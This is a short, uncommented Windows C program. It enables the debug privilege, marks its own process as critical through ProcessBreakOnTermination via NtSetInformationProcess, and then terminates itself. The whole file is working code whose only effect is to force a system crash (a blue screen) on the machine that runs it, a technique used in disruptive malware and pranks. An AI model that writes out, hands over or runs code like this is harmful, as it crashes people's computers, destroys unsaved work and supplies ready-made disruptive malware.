#include <windows.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *pfnNtSetInformationProcess)(HANDLE, ULONG, PVOID, ULONG);

#define ProcessBreakOnTermination 29
#define SE_DEBUG_PRIVILEGE 20

int main(void) {
    BOOLEAN bEnabled = FALSE;
    ULONG uCritical = 1;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll == NULL) return 1;

    pfnRtlAdjustPrivilege RtlAdjustPrivilege =
        (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    pfnNtSetInformationProcess NtSetInformationProcess =
        (pfnNtSetInformationProcess)GetProcAddress(hNtdll, "NtSetInformationProcess");

    if (RtlAdjustPrivilege == NULL || NtSetInformationProcess == NULL) return 1;

    RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &bEnabled);
    NtSetInformationProcess(GetCurrentProcess(), ProcessBreakOnTermination,
                            &uCritical, sizeof(uCritical));

    TerminateProcess(GetCurrentProcess(), 1);
    return 0;
}